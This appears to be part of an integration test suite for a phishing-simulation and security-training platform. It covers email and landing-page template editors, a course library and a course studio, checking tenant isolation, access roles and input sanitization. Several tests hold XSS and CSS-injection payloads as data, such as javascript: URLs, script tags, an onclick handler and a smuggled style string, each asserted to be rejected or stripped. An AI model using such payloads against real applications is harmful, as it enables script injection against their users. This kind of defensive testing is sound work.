  const email = (await api('/email-templates', { method: 'POST', body: JSON.stringify({ name: `Visual email ${stamp}`, subject: 'Sujet {{first_name}}', category: 'Général', contentType: 'HTML', editorMode: 'VISUAL', blocks: { version: 1, blocks: [heading, button], designTokens: { primaryColor: '#2563eb', backgroundColor: '#f3f4f6', fontFamily: 'Arial' } }, body: smuggledBody }) }, orgA.accessToken)).body;
  assert(email.editorMode === 'VISUAL', 'the template is stored as VISUAL mode');
  assert(!email.body.includes('<script>') && !email.body.includes('this-should-never-be-stored'), "a client-supplied `body` is completely ignored for a VISUAL template — never a mass-assignment path to ship arbitrary HTML");
  assert(email.body.includes('<table'), 'the compiled e-mail body is table-based (the block renderer never uses flex/grid for e-mail)');
  assert(!/display:\s*flex/.test(email.body), 'no flex layout leaks into the compiled e-mail HTML');
  assert(email.body.includes('{{first_name}}') && email.body.includes('{{link}}'), 'variables inside block text/href survive compilation untouched');
  assert(email.blocks?.blocks?.length === 2, 'the block document itself is persisted (round-trip source for reopening the editor), not just the compiled HTML');

  // --- landing: div/flex-based, no table ---
  const landing = (await api('/page-templates', { method: 'POST', body: JSON.stringify({ name: `Visual landing ${stamp}`, description: '', category: 'Général', contentType: 'HTML', editorMode: 'VISUAL', blocks: { version: 1, blocks: [heading, columns], designTokens: { primaryColor: '#2563eb', backgroundColor: '#ffffff', fontFamily: 'Arial' } } }) }, orgA.accessToken)).body;
  assert(!landing.body.includes('<table'), 'the compiled landing body has no table (it renders in a real browser, not an e-mail client)');
  assert(/display:\s*flex/.test(landing.body), 'the COLUMNS block uses flex for landing (now a supported inline-style property)');

  // --- security: the block validator rejects dangerous content, same guarantees as HTML mode ---
  const evilHref = { ...button, props: { ...button.props, href: 'javascript:alert(1)' } };
  const r1 = await api('/email-templates', { method: 'POST', body: JSON.stringify({ name: `Evil ${stamp}`, subject: 'x', category: 'Général', contentType: 'HTML', editorMode: 'VISUAL', blocks: { version: 1, blocks: [evilHref], designTokens: { primaryColor: '#000', backgroundColor: '#fff', fontFamily: 'Arial' } } }) }, orgA.accessToken);
  assert(r1.status === 400, 'a javascript: URL on a button href is rejected (400) before it ever reaches the renderer');
  const unknownType = await api('/email-templates', { method: 'POST', body: JSON.stringify({ name: `Evil2 ${stamp}`, subject: 'x', category: 'Général', contentType: 'HTML', editorMode: 'VISUAL', blocks: { version: 1, blocks: [{ id: 'x', type: 'SCRIPT', props: {} }], designTokens: { primaryColor: '#000', backgroundColor: '#fff', fontFamily: 'Arial' } } }) }, orgA.accessToken);
  assert(unknownType.status === 400, 'an unknown block type is rejected, not silently dropped or passed through');
  const missingBlocks = await api('/email-templates', { method: 'POST', body: JSON.stringify({ name: `Evil3 ${stamp}`, subject: 'x', category: 'Général', contentType: 'HTML', editorMode: 'VISUAL' }) }, orgA.accessToken);
  assert(missingBlocks.status === 400, 'blocks is required when editorMode is VISUAL — not silently defaulted to an empty template');

  // --- draft preview (unsaved VISUAL content) goes through the same compiler ---
  const draftPreview = (await api('/templates/preview', { method: 'POST', body: JSON.stringify({ editorMode: 'VISUAL', blocks: { version: 1, blocks: [heading, button], designTokens: { primaryColor: '#2563eb', backgroundColor: '#f3f4f6', fontFamily: 'Arial' } }, templateKind: 'EMAIL' }) }, orgA.accessToken)).body;
  assert(draftPreview.html.includes('Bonjour Jean'), 'an unsaved VISUAL draft preview substitutes sample variables, same as a stored template');
  assert(draftPreview.html.includes('<table'), 'and uses the same table-based e-mail compiler');

  // --- update: editing blocks recompiles body ---
  const editedBlocks = { version: 1, blocks: [{ ...heading, props: { ...heading.props, text: 'Titre modifié' } }], designTokens: { primaryColor: '#2563eb', backgroundColor: '#f3f4f6', fontFamily: 'Arial' } };
  const updated = (await api(`/email-templates/${email.id}`, { method: 'PATCH', body: JSON.stringify({ name: email.name, subject: email.subject, category: email.category, contentType: 'HTML', editorMode: 'VISUAL', blocks: editedBlocks, isActive: true }) }, orgA.accessToken)).body;
  assert(updated.body.includes('Titre modifié') && !updated.body.includes('Consulter'), 'editing the block document recompiles body — the button block was removed and no longer appears');

  // --- duplicate: blocks copied, editable independently ---
  const duplicated = (await api(`/email-templates/${email.id}/duplicate`, { method: 'POST' }, orgA.accessToken)).body;
  assert(duplicated.editorMode === 'VISUAL' && duplicated.blocks?.blocks?.length === updated.blocks.blocks.length, 'duplicating a VISUAL template copies its block document, not just the compiled HTML');

  // --- cross-tenant: org B never sees org A's VISUAL template ---
  assert((await api(`/email-templates/${email.id}`, {}, orgB.accessToken)).status === 404, "org B cannot read org A's VISUAL template by ID");

  // --- end to end: a real campaign built from two VISUAL templates ---
  const employee = (await api('/employees', { method: 'POST', body: JSON.stringify({ email: `visual-check-${stamp}@example.com`, firstName: 'Vis', lastName: 'Uel' }) }, orgA.accessToken)).body;
  const campaign = (await api('/campaigns', { method: 'POST', body: JSON.stringify({ name: `Visual check ${stamp}`, objective: 'REDUCE_CLICKS', emailTemplateId: duplicated.id, landingPageTemplateId: landing.id, employeeIds: [employee.id] }) }, orgA.accessToken)).body;
  const launch = (await api(`/campaigns/${campaign.id}/launch`, { method: 'POST' }, orgA.accessToken)).body;
  const token = launch._devTrackingUrls[0].trackingUrl.split('/').pop();
  const click = await fetch(`${PUBLIC_URL}/t/${token}`, { redirect: 'manual' });
  const served = await (await fetch(click.headers.get('location'))).text();
  assert(served.includes('Bonjour') && /display:\s*flex/.test(served), 'the served landing page (built from VISUAL blocks) actually renders with its flex column layout');
  assert((await deleteCampaignWhenSent(campaign.id, orgA.accessToken)).status === 200, 'cleanup');
  assert((await api(`/email-templates/${email.id}`, { method: 'DELETE' }, orgA.accessToken)).status === 200, 'cleanup');
  assert((await api(`/email-templates/${duplicated.id}`, { method: 'DELETE' }, orgA.accessToken)).status === 200, 'cleanup');
  assert((await api(`/page-templates/${landing.id}`, { method: 'DELETE' }, orgA.accessToken)).status === 200, 'cleanup');
}

async function testVisualBlockEditorV2(orgA) {
  console.log('\nTemplate Studio visual editor — v2: container styling, column ratios, responsive stacking, social block, design tokens');
  const stamp = Date.now();

  const boxedHeading = { id: 'h1', type: 'HEADING', container: { backgroundColor: '#0f172a', paddingTop: 40, paddingBottom: 40, paddingX: 20 }, props: { text: 'Bonjour {{first_name}}', level: 1, align: 'center', color: '#ffffff', fontSize: 28, bold: true, italic: false, underline: true } };
  const asymmetricColumns = { id: 'c1', type: 'COLUMNS', container: { backgroundColor: null, paddingTop: 8, paddingBottom: 8, paddingX: 0 }, props: { columns: [[boxedHeading], [boxedHeading]], widths: [30, 70], gap: 16 } };
  const social = { id: 's1', type: 'SOCIAL', container: { backgroundColor: null, paddingTop: 8, paddingBottom: 8, paddingX: 0 }, props: { links: [{ platform: 'linkedin', url: 'https://linkedin.com/company/acme' }], align: 'center' } };

  const email = (await api('/email-templates', { method: 'POST', body: JSON.stringify({ name: `v2 ${stamp}`, subject: 'x', category: 'Général', contentType: 'HTML', editorMode: 'VISUAL', blocks: { version: 1, blocks: [boxedHeading, asymmetricColumns, social], designTokens: { primaryColor: '#2563eb', backgroundColor: '#f3f4f6', fontFamily: 'Arial', contentWidth: 480 } } }) }, orgA.accessToken)).body;

  assert(email.body.includes('background-color:#0f172a'), 'a block-level container background survives compilation and the sanitizer (the colored hero band)');
  assert(email.body.includes('font-weight:bold') && email.body.includes('text-decoration:underline'), 'bold/underline text formatting survives compilation');
  assert(email.body.includes('width:30%') && email.body.includes('width:70%'), 'an asymmetric 30/70 column ratio is respected, not forced to an even split');
  assert(email.body.includes('@media (max-width:480px)') && email.body.includes('!important'), 'a responsive column-stacking media query is emitted for e-mail (real mobile behavior, not just a desktop layout)');
  assert(email.body.includes('max-width:480px'), "the custom design-token content width (480px, not the 600px default) is respected");
  assert(email.body.includes('LinkedIn') && email.body.includes('https://linkedin.com/company/acme'), 'the SOCIAL block renders a real, clickable link with a recognizable label');

  // --- security: the new fields are validated exactly as strictly as the original ones ---
  const evilContainer = { ...boxedHeading, container: { backgroundColor: '#000; } body { display:none', paddingTop: 8, paddingBottom: 8, paddingX: 0 } };
  const r1 = (await api('/email-templates', { method: 'POST', body: JSON.stringify({ name: `v2evil1 ${stamp}`, subject: 'x', category: 'Général', contentType: 'HTML', editorMode: 'VISUAL', blocks: { version: 1, blocks: [evilContainer], designTokens: { primaryColor: '#2563eb', backgroundColor: '#f3f4f6', fontFamily: 'Arial', contentWidth: 600 } } }) }, orgA.accessToken)).body;
  assert(!r1.body.includes('display:none'), 'an invalid container background color is rejected server-side (falls back to transparent), never passed through verbatim');

  const evilSocial = { id: 's2', type: 'SOCIAL', props: { links: [{ platform: 'website', url: 'javascript:alert(1)' }], align: 'center' } };
  const r2 = await api('/email-templates', { method: 'POST', body: JSON.stringify({ name: `v2evil2 ${stamp}`, subject: 'x', category: 'Général', contentType: 'HTML', editorMode: 'VISUAL', blocks: { version: 1, blocks: [evilSocial] } }) }, orgA.accessToken);
  assert(r2.status === 400, 'a javascript: URL on a social link is rejected (400), the same guarantee as every other link field');

  // --- landing: no media query needed (flex naturally wraps), but the ratio and container still apply ---
  const landing = (await api('/page-templates', { method: 'POST', body: JSON.stringify({ name: `v2 landing ${stamp}`, description: '', category: 'Général', contentType: 'HTML', editorMode: 'VISUAL', blocks: { version: 1, blocks: [boxedHeading, asymmetricColumns], designTokens: { primaryColor: '#2563eb', backgroundColor: '#f3f4f6', fontFamily: 'Arial', contentWidth: 600 } } }) }, orgA.accessToken)).body;
  assert(landing.body.includes('background-color:#0f172a'), 'the container background applies in landing too');
  // The renderer writes the ratio as flex-grow weights (`flex:30 1 0%` / `flex:70 1 0%`), the same 30/70 split as a flex-basis would give.
  assert(landing.body.includes('flex:30 1 0%') && landing.body.includes('flex:70 1 0%'), 'the column ratio applies (30/70) in landing');

  assert((await api(`/email-templates/${email.id}`, { method: 'DELETE' }, orgA.accessToken)).status === 200, 'cleanup');
  assert((await api(`/page-templates/${landing.id}`, { method: 'DELETE' }, orgA.accessToken)).status === 200, 'cleanup');
}

async function testTrainingLibrary(orgA, orgB) {
  console.log('\nTraining library: scopes, drafts, tenant isolation, RBAC, filters, pagination, selection safety');
  const stamp = Date.now();
  const A = orgA.accessToken;
  const B = orgB.accessToken;

  // --- Humely (PLATFORM) courses: visible to every tenant, seeded idempotently ---
  const platform = await api('/trainings?scope=PLATFORM&limit=50', {}, A);
  assert(platform.status === 200 && Array.isArray(platform.body.data), 'GET /trainings answers { data, pagination }');
  assert(platform.body.pagination && platform.body.pagination.page === 1 && platform.body.pagination.total >= 6 && platform.body.pagination.totalPages >= 1, 'the pagination block reports page, limit, total and totalPages');
  assert(platform.body.data.length >= 6 && platform.body.data.every((t) => t.scope === 'PLATFORM' && t.status === 'PUBLISHED' && t.isPlatform === true), 'the Humely library holds published PLATFORM courses');
  const titles = platform.body.data.map((t) => t.title);
  assert(new Set(titles).size === titles.length, 'no Humely course is duplicated by the seed (idempotent)');
  assert(platform.body.data.every((t) => !('content' in t) && !('quiz' in t) && !('organizationId' in t)), 'a listing never carries the course content, the quiz or an organization id');
  const platformCourse = platform.body.data[0];
  assert((await api(`/trainings/${platformCourse.id}`, {}, B)).status === 200, 'another tenant can also read a Humely course');

  // --- creating: the server decides tenant, scope, status and author ---
  const created = await api('/trainings', { method: 'POST', body: JSON.stringify({ title: `Sécurité commerciale ${stamp}`, description: 'Pour l’équipe commerciale', category: 'Phishing', durationMinutes: 12, difficulty: 'BEGINNER', thumbnailUrl: 'https://example.com/cover.png' }) }, A);
  assert(created.status === 201, `an OWNER creates a course (got ${created.status})`);
  const course = created.body;
  assert(course.scope === 'ORGANIZATION' && course.status === 'DRAFT' && course.isPlatform === false && course.canEdit === true, 'it is an ORGANIZATION course, in DRAFT, editable by its owner');
  assert(course.thumbnailUrl === 'https://example.com/cover.png', 'a cover image supplied at creation is stored');
  assert((await api('/trainings', { method: 'POST', body: JSON.stringify({ title: `Bad thumb ${stamp}`, thumbnailUrl: 'javascript:alert(1)' }) }, A)).status === 400, 'a non-https thumbnail is rejected at creation too');
  assert(/^securite-commerciale-\d+$/.test(course.slug) && course.publishedAt === null, 'it gets a stable accent-free slug and is not published');
  const again = await api('/trainings', { method: 'POST', body: JSON.stringify({ title: `Sécurité commerciale ${stamp}` }) }, A);
  assert(again.status === 201 && again.body.slug === `${course.slug}-2` && again.body.durationMinutes === null, 'the same title in the same organization gets a unique slug, and duration stays empty when not given');

  for (const [field, value] of [['organizationId', orgB.user?.tenantId ?? '00000000-0000-0000-0000-000000000000'], ['scope', 'PLATFORM'], ['status', 'PUBLISHED'], ['createdBy', 'someone'], ['slug', 'x']]) {
    const forged = await api('/trainings', { method: 'POST', body: JSON.stringify({ title: `Forged ${field} ${stamp}`, [field]: value }) }, A);
    assert(forged.status === 400, `a request carrying "${field}" is rejected outright (the server alone decides it) (got ${forged.status})`);
  }
  assert((await api('/trainings', { method: 'POST', body: JSON.stringify({ title: '   ' }) }, A)).status === 400, 'a blank title is rejected');
  assert((await api('/trainings', { method: 'POST', body: JSON.stringify({ title: 'Ok', durationMinutes: 100000 }) }, A)).status === 400, 'an absurd duration is rejected');
  assert((await api('/trainings', { method: 'POST', body: JSON.stringify({ title: 'Ok', difficulty: 'EXPERT' }) }, A)).status === 400, 'an unknown difficulty is rejected');

  // --- tenant isolation (IDOR / BOLA) ---
  assert((await api(`/trainings/${course.id}`, {}, B)).status === 404, "org B cannot read org A's course by id");
  assert((await api(`/trainings/${course.id}`, { method: 'PATCH', body: JSON.stringify({ title: 'Hijacked' }) }, B)).status === 404, "org B cannot modify org A's course");
  assert((await api(`/trainings/${course.id}`, { method: 'DELETE' }, B)).status === 404, "org B cannot archive org A's course");
  assert((await api(`/training/${course.id}`, {}, B)).status === 404, "the legacy endpoint does not leak it to org B either");
  const bList = await api(`/trainings?scope=ORGANIZATION&limit=50`, {}, B);
  assert(bList.status === 200 && !bList.body.data.some((t) => t.id === course.id), "org B's own library never contains org A's course");
  assert((await api('/trainings/not-a-uuid', {}, A)).status === 400, 'a malformed id is a clean 400');
  assert((await api('/trainings')).status === 401, 'the library requires authentication');
  const stillTitle = (await api(`/trainings/${course.id}`, {}, A)).body.title;
  assert(stillTitle === `Sécurité commerciale ${stamp}`, 'the refused attempts changed nothing');

  // --- Humely courses are readable but never modifiable by a tenant ---
  assert((await api(`/trainings/${platformCourse.id}`, { method: 'PATCH', body: JSON.stringify({ title: 'Mine now' }) }, A)).status === 403, 'a tenant cannot modify a Humely course');
  assert((await api(`/trainings/${platformCourse.id}`, { method: 'DELETE' }, A)).status === 403, 'a tenant cannot archive a Humely course');
  assert((await api(`/training/${platformCourse.id}`, { method: 'PATCH', body: JSON.stringify({ title: 'Mine now', category: 'X' }) }, A)).status === 403, 'nor through the legacy content endpoint');
  const platformDetail = (await api(`/trainings/${platformCourse.id}`, {}, A)).body;
  assert(platformDetail.canEdit === false, 'the detail says a Humely course is not editable by a tenant');
  // A Humely course migrated to the Course Studio (studio === true) carries its real content in a published version, not
  // the legacy content/quiz columns — its contentSummary is legitimately 0/0. A still-legacy one keeps the old counts.
  // Whichever kind this happens to be (platform.body.data[0] sorts by category, so it is not stable across seed changes),
  // the invariant this test actually cares about is which shape produced which summary, not a specific course.
  if (platformDetail.studio) {
    assert(platformDetail.contentSummary.steps === 0 && platformDetail.contentSummary.questions === 0, 'a studio-authored Humely course has no legacy step/question counts — its content lives in a published version instead');
  } else {
    assert(platformDetail.contentSummary.steps > 0 && platformDetail.contentSummary.questions > 0, 'a legacy Humely course summarizes its content (counts only)');
  }

  // --- updating metadata ---
  const patched = await api(`/trainings/${course.id}`, { method: 'PATCH', body: JSON.stringify({ title: `Sécurité commerciale v2 ${stamp}`, durationMinutes: 15, thumbnailUrl: 'https://example.com/cover.png' }) }, A);
  assert(patched.status === 200 && patched.body.durationMinutes === 15 && patched.body.slug === course.slug, 'metadata can be updated and the slug stays stable when renaming');
  assert((await api(`/trainings/${course.id}`, { method: 'PATCH', body: JSON.stringify({ thumbnailUrl: 'javascript:alert(1)' }) }, A)).status === 400, 'a non-https thumbnail URL is rejected');
  assert((await api(`/trainings/${course.id}`, { method: 'PATCH', body: JSON.stringify({ status: 'PUBLISHED' }) }, A)).status === 400, 'publishing is not possible yet (no status in the update contract)');
  assert((await api(`/trainings/${course.id}`, { method: 'PATCH', body: JSON.stringify({ scope: 'PLATFORM' }) }, A)).status === 400, 'a course cannot be turned into a Humely one');

  // --- RBAC: an ANALYST reads but cannot write ---
  const analystEmail = `training-analyst-${stamp}@example.com`;
  await createMember({ firstName: 'Ana', lastName: 'Lyst', email: analystEmail, password: 'Password123!', role: 'ANALYST' }, A);
  const analyst = await login(analystEmail, 'Password123!');
  assert((await api('/trainings', {}, analyst.accessToken)).status === 200, 'an ANALYST can browse the library');
  assert((await api(`/trainings/${course.id}`, {}, analyst.accessToken)).status === 200, 'an ANALYST can open a course of the organization');
  assert((await api('/trainings', { method: 'POST', body: JSON.stringify({ title: 'Nope' }) }, analyst.accessToken)).status === 403, 'an ANALYST cannot create a course');
  assert((await api(`/trainings/${course.id}`, { method: 'PATCH', body: JSON.stringify({ title: 'Nope' }) }, analyst.accessToken)).status === 403, 'an ANALYST cannot modify a course');
  assert((await api(`/trainings/${course.id}`, { method: 'DELETE' }, analyst.accessToken)).status === 403, 'an ANALYST cannot archive a course');

  // --- filters, search, pagination ---
  const mine = await api('/trainings?scope=ORGANIZATION', {}, A);
  assert(mine.body.data.every((t) => t.scope === 'ORGANIZATION') && mine.body.data.some((t) => t.id === course.id), 'scope=ORGANIZATION lists only the organization’s courses');
  assert(mine.body.data.find((t) => t.id === course.id).authorName === 'Owner A', 'an organization course shows its author');
  const search = await api(`/trainings?search=${encodeURIComponent(`v2 ${stamp}`)}`, {}, A);
  assert(search.body.data.length === 1 && search.body.data[0].id === course.id, 'search finds a course by its title');
  assert((await api(`/trainings?search=${encodeURIComponent('100%')}`, {}, A)).body.data.length === 0, 'a "%" in a search is literal, not a wildcard');
  const byStatus = await api('/trainings?status=DRAFT&scope=ORGANIZATION', {}, A);
  assert(byStatus.body.data.length >= 2 && byStatus.body.data.every((t) => t.status === 'DRAFT'), 'status=DRAFT lists drafts');
  assert((await api('/trainings?status=DRAFT&scope=PLATFORM', {}, A)).body.data.length === 0, 'no Humely draft is ever exposed to a tenant');
  const byCategory = await api('/trainings?category=Phishing&scope=ORGANIZATION', {}, A);
  assert(byCategory.body.data.some((t) => t.id === course.id) && byCategory.body.data.every((t) => t.category === 'Phishing'), 'category filters server-side');
  const page1 = await api('/trainings?scope=PLATFORM&limit=2&page=1', {}, A);
  const page2 = await api('/trainings?scope=PLATFORM&limit=2&page=2', {}, A);
  assert(page1.body.data.length === 2 && page1.body.pagination.limit === 2 && page1.body.pagination.totalPages >= 3, 'limit and page are honored');
  assert(page1.body.data.every((t) => !page2.body.data.some((u) => u.id === t.id)), 'two pages never overlap');
  assert((await api('/trainings?limit=1000', {}, A)).status === 400, 'a limit beyond the maximum is refused');
  assert((await api('/trainings?scope=EVERYTHING', {}, A)).status === 400, 'an unknown scope is refused');
  assert((await api('/trainings?organizationId=x', {}, A)).status === 400, 'an unknown query parameter (organizationId) is refused');

  // --- a draft cannot be attached to a campaign, nor offered by the pickers ---
  const pickers = await api('/training', {}, A);
  assert(pickers.status === 200 && !pickers.body.some((t) => t.id === course.id) && pickers.body.some((t) => t.id === platformCourse.id), 'the pickers list published courses only (never a draft)');
  const emp = await api('/employees', { method: 'POST', body: JSON.stringify({ firstName: 'Tra', lastName: 'Inee', email: `trainee-${stamp}@example.com` }) }, A);
  const scenarioId = (await api('/scenarios', {}, A)).body[0]?.id;
  const campaignBody = (trainingId) => JSON.stringify({ name: `Training link ${stamp}`, objective: 'REDUCE_CLICKS', scenarioId, employeeIds: [emp.body.id], trainingId });
  assert((await api('/campaigns', { method: 'POST', body: campaignBody(course.id) }, A)).status === 404, 'a DRAFT course cannot be attached to a campaign');
  const otherTenant = await api('/trainings', { method: 'POST', body: JSON.stringify({ title: `Org B course ${stamp}` }) }, B);
  assert((await api('/campaigns', { method: 'POST', body: campaignBody(otherTenant.body.id) }, A)).status === 404, "another tenant's course id cannot be attached to a campaign");
  const attached = await api('/campaigns', { method: 'POST', body: campaignBody(platformCourse.id) }, A);
  assert(attached.status === 201 && attached.body.trainingId === platformCourse.id, 'a published Humely course can be attached');

  // --- archiving is logical, idempotent, hides the course, and keeps existing links alive ---
  const archived = await api(`/trainings/${course.id}`, { method: 'DELETE' }, A);
  assert(archived.status === 200 && archived.body.status === 'ARCHIVED', 'DELETE archives (status ARCHIVED)');
  assert((await api(`/trainings/${course.id}`, { method: 'DELETE' }, A)).status === 200, 'archiving twice is harmless');
  assert(!(await api('/trainings?scope=ORGANIZATION', {}, A)).body.data.some((t) => t.id === course.id), 'an archived course leaves the default listing');
  assert((await api('/trainings?scope=ORGANIZATION&status=ARCHIVED', {}, A)).body.data.some((t) => t.id === course.id), 'it can still be listed explicitly with status=ARCHIVED');
  assert((await api(`/trainings/${course.id}`, {}, A)).body.status === 'ARCHIVED', 'it remains readable by id (existing links keep working)');
  assert((await api(`/trainings/${course.id}`, { method: 'PATCH', body: JSON.stringify({ title: 'Too late' }) }, A)).status === 409, 'an archived course can no longer be edited');
}

async function testCourseListSorting(orgA) {
  console.log('\nCourse list: sorting by title, server side (list view)');
  const A = orgA.accessToken;
  const stamp = Date.now();
  for (const title of [`zz-sort-${stamp}`, `AA-sort-${stamp}`, `mm-sort-${stamp}`]) await api('/trainings', { method: 'POST', body: JSON.stringify({ title }) }, A);
  const list = async (sort) => (await api(`/trainings?scope=ORGANIZATION&limit=50${sort ? `&sort=${sort}` : ''}`, {}, A)).body.data.map((t) => t.title).filter((t) => t.endsWith(`-sort-${stamp}`));
  assert((await list('name_asc')).join() === `AA-sort-${stamp},mm-sort-${stamp},zz-sort-${stamp}`, 'name_asc sorts A→Z, case-insensitively');
  assert((await list('name_desc')).join() === `zz-sort-${stamp},mm-sort-${stamp},AA-sort-${stamp}`, 'name_desc sorts Z→A');
  assert((await api('/trainings?sort=chaos', {}, A)).status === 400, 'an unknown sort is refused');
  assert((await list('recent')).length === 3 && (await list()).length === 3, 'the default and "recent" orders still return everything');
}

async function testCourseStudio(orgA, orgB) {
  console.log('\nCourse Studio: content model, revision lock, tenant isolation, RBAC, publish/versioning, XSS');
  const stamp = Date.now();
  const A = orgA.accessToken;
  const B = orgB.accessToken;

  const validContent = (over = {}) => ({
    version: 1,
    objectives: ['Reconnaître un lien suspect'],
    sections: [{
      id: 'sec1', title: 'Introduction',
      items: [
        { id: 'i1', type: 'SLIDE', title: 'Bienvenue', content: '<p>Un <b>texte</b> de bienvenue.</p>' },
        { id: 'i2', type: 'QUESTION', kind: 'SINGLE', prompt: 'Que faire ?', description: '', options: [{ id: 'a', text: 'Cliquer' }, { id: 'b', text: 'Vérifier' }], correctOptionIds: ['b'], explanationCorrect: 'Bien.', explanationIncorrect: 'Non.' },
      ],
    }],
    ...over,
  });

  const created = await api('/trainings', { method: 'POST', body: JSON.stringify({ title: `Studio ${stamp}` }) }, A);
  const trainingId = created.body.id;

  // --- a fresh course has exactly one editable draft, empty, revision 0 ---
  const initialContent = await api(`/trainings/${trainingId}/content`, {}, A);
  assert(initialContent.status === 200 && initialContent.body.revision === 0, 'a new course starts with a draft at revision 0');
  assert(Array.isArray(initialContent.body.content.sections) && initialContent.body.content.sections.length === 0, 'its content starts empty');
  const initialVersions = await api(`/trainings/${trainingId}/versions`, {}, A);
  assert(initialVersions.body.length === 1 && initialVersions.body[0].versionNumber === 1 && initialVersions.body[0].state === 'DRAFT', 'exactly one version exists yet: v1, DRAFT');

  // --- authentication / malformed id ---
  assert((await api(`/trainings/${trainingId}/content`)).status === 401, 'reading content requires authentication');
  assert((await api('/trainings/not-a-uuid/content', {}, A)).status === 400, 'a malformed training id on the content route is a clean 400');

  // --- autosave: a valid document is accepted and the revision advances ---
  const saved = await api(`/trainings/${trainingId}/content`, { method: 'PATCH', body: JSON.stringify({ revision: 0, content: validContent() }) }, A);
  assert(saved.status === 200 && saved.body.revision === 1, `a valid autosave is accepted and bumps the revision (got ${saved.status})`);
  assert(saved.body.content.sections[0].items.length === 2, 'the saved content round-trips');

  // --- optimistic concurrency: a stale revision is refused, never silently overwritten ---
  const stale = await api(`/trainings/${trainingId}/content`, { method: 'PATCH', body: JSON.stringify({ revision: 0, content: validContent() }) }, A);
  assert(stale.status === 409, `reusing an already-superseded revision is refused (got ${stale.status})`);
  const afterStale = await api(`/trainings/${trainingId}/content`, {}, A);
  assert(afterStale.body.revision === 1, 'the refused stale write left the stored revision untouched');

  // --- malformed / dangerous content is rejected outright ---
  for (const [label, bad] of [
    ['wrong version', { ...validContent(), version: 2 }],
    ['unknown item type', { version: 1, objectives: [], sections: [{ id: 's', title: 'x', items: [{ id: 'i', type: 'HOTSPOT' }] }] }],
    ['slide with a non-string content field', { version: 1, objectives: [], sections: [{ id: 's', title: 'x', items: [{ id: 'i', type: 'SLIDE', title: 't', content: { not: 'a string' } }] }] }],
    ['slide title over the length cap', { version: 1, objectives: [], sections: [{ id: 's', title: 'x', items: [{ id: 'i', type: 'SLIDE', title: 'x'.repeat(201), content: '<p>x</p>' }] }] }],
  ]) {
    const res = await api(`/trainings/${trainingId}/content`, { method: 'PATCH', body: JSON.stringify({ revision: 1, content: bad }) }, A);
    assert(res.status === 400, `${label} is rejected (got ${res.status})`);
  }
  assert((await api(`/trainings/${trainingId}/content`, {}, A)).body.revision === 1, 'none of the rejected writes changed the stored revision');

  // --- XSS: a plain-text field (title) stores a <script> payload as inert literal text; the ONE rich-text field (a slide's
  // content) is real HTML from the studio's toolbar, so it goes through real sanitization instead — script/handlers/unsafe
  // URLs are stripped, the allowed formatting tags survive. ---
  const xss = '<script>alert(1)</script>';
  const xssSaved = await api(`/trainings/${trainingId}/content`, { method: 'PATCH', body: JSON.stringify({ revision: 1, content: validContent({ sections: [{ id: 'sec1', title: 'x', items: [{ id: 'k', type: 'KEY_POINT', title: xss, body: xss }] }] }) }) }, A);
  assert(xssSaved.status === 200 && xssSaved.body.content.sections[0].items[0].title === xss, 'a <script> payload in a plain-text field is stored verbatim as literal text, not rejected as unsafe HTML');
  const xssReloaded = await api(`/trainings/${trainingId}/content`, {}, A);
  assert(xssReloaded.body.content.sections[0].items[0].title === xss, 'and comes back unchanged — no server-side stripping, no execution path exists for it either (plain JSON, rendered as text by the frontend)');

  const richXss = await api(`/trainings/${trainingId}/content`, { method: 'PATCH', body: JSON.stringify({ revision: 2, content: validContent({ sections: [{ id: 'sec1', title: 'x', items: [{ id: 's1', type: 'SLIDE', title: 'x', content: '<p onclick="alert(1)">safe <b>bold</b></p><script>alert(1)</script><a href="javascript:alert(1)">bad link</a>' }] }] }) }) }, A);
  const richContent = richXss.body.content.sections[0].items[0].content;
  assert(richXss.status === 200 && !richContent.includes('<script') && !richContent.includes('onclick') && !richContent.includes('javascript:'), `a slide's rich content is genuinely sanitized: <script>, onclick and javascript: links are stripped (got ${richContent})`);
  assert(richContent.includes('<b>bold</b>') && richContent.includes('safe'), 'while the allowed formatting (bold) and the visible text survive');
  assert((await api(`/trainings/${trainingId}/content`, {}, A)).body.content.sections[0].items[0].content === richContent, 'the sanitized version is what is actually stored, not just what this one response happened to show');

  // --- tenant isolation (IDOR/BOLA) ---
  assert((await api(`/trainings/${trainingId}/content`, {}, B)).status === 404, "org B cannot read org A's draft content");
  assert((await api(`/trainings/${trainingId}/content`, { method: 'PATCH', body: JSON.stringify({ revision: 2, content: validContent() }) }, B)).status === 404, "org B cannot write org A's draft content");
  assert((await api(`/trainings/${trainingId}/versions`, {}, B)).status === 404, "org B cannot list org A's versions");
  assert((await api(`/trainings/${trainingId}/publish`, { method: 'POST' }, B)).status === 404, "org B cannot publish org A's course");

  // --- a Humely (PLATFORM) course has no studio: reading/writing/publishing its content is refused, not silently empty ---
  const platformCourse = (await api('/trainings?scope=PLATFORM&limit=1', {}, A)).body.data[0];
  assert((await api(`/trainings/${platformCourse.id}/content`, {}, A)).status === 403, 'a tenant cannot open the studio on a Humely course');
  assert((await api(`/trainings/${platformCourse.id}/publish`, { method: 'POST' }, A)).status === 403, 'nor publish one');

  // --- RBAC: an ANALYST reads the studio but cannot write to it ---
  const analystEmail = `studio-analyst-${stamp}@example.com`;
  await createMember({ firstName: 'Stu', lastName: 'Dio', email: analystEmail, password: 'Password123!', role: 'ANALYST' }, A);
  const analyst = await login(analystEmail, 'Password123!');
  assert((await api(`/trainings/${trainingId}/content`, {}, analyst.accessToken)).status === 200, 'an ANALYST can read the draft content');
  assert((await api(`/trainings/${trainingId}/versions`, {}, analyst.accessToken)).status === 200, 'an ANALYST can read the version history');
  assert((await api(`/trainings/${trainingId}/content`, { method: 'PATCH', body: JSON.stringify({ revision: 2, content: validContent() }) }, analyst.accessToken)).status === 403, 'an ANALYST cannot autosave content');
  assert((await api(`/trainings/${trainingId}/publish`, { method: 'POST' }, analyst.accessToken)).status === 403, 'an ANALYST cannot publish');

  // --- publish is a checklist, not a silent success: genuinely empty content blocks it ---
  const emptyCourse = await api('/trainings', { method: 'POST', body: JSON.stringify({ title: `Empty studio ${stamp}` }) }, A);
  const blockedPublish = await api(`/trainings/${emptyCourse.body.id}/publish`, { method: 'POST' }, A);
  assert(blockedPublish.status === 400, `publishing a course with no content at all is blocked (got ${blockedPublish.status})`);

  // --- publishing: v1 becomes PUBLISHED and immutable, a fresh v2 DRAFT opens immediately ---
  const publish1 = await api(`/trainings/${trainingId}/publish`, { method: 'POST' }, A);
  assert(publish1.status === 201 || publish1.status === 200, `publishing a real course succeeds (got ${publish1.status}, ${JSON.stringify(publish1.body)})`);
